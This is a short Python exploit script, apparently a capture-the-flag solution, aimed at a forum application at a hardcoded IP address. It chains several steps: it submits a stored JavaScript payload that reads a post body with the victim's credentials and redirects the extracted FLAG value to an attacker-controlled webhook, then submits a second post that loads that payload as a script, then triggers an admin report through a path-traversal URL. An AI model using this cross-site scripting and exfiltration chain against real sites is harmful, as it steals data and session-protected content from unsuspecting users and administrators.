from urllib.parse import quote
import re
import requests

FORUM = "http://185.205.203.123:1203"
MY_HOOK = "http://185.205.203.123:1205/r/a3b0c9e86a224b71b18e75a1d914a1a6"
MY_HOOK_VIEW = "http://185.205.203.123:1205/view/a3b0c9e86a224b71b18e75a1d914a1a6"
print(f"Flag will be sent to:\n                        {MY_HOOK_VIEW}")

def submit(body):
    r = s.post(FORUM + "/", data={"title": "sth", "body": body}, allow_redirects=False)
    post_id = re.search(r"/posts/(\d+)", r.headers["Location"]).group(1)
    return post_id

s = requests.Session()

post1 = f"""
fetch('/api/posts/1/body', {{credentials:'include'}})
.then(r => r.text())
.then(query => location='{MY_HOOK}?d='
            +encodeURIComponent(query.match(/FLAG=[^\\s\\n\\r]+/)[0]))
"""

id1 = submit(post1)

post2 = f"""
    <!doctype html><script
        src="/api/posts/{id1}/body?contentType=application/javascript">
    </script>
"""
id2 = submit(post2)

path = f"2115\\..\\..\\api\\posts\\{id2}\\body?contentType=text/html"
url_path = quote(path, safe="")
print("\n" + url_path + "\n")

url = f"{FORUM}/posts/{url_path}/report"

r = s.post(url)
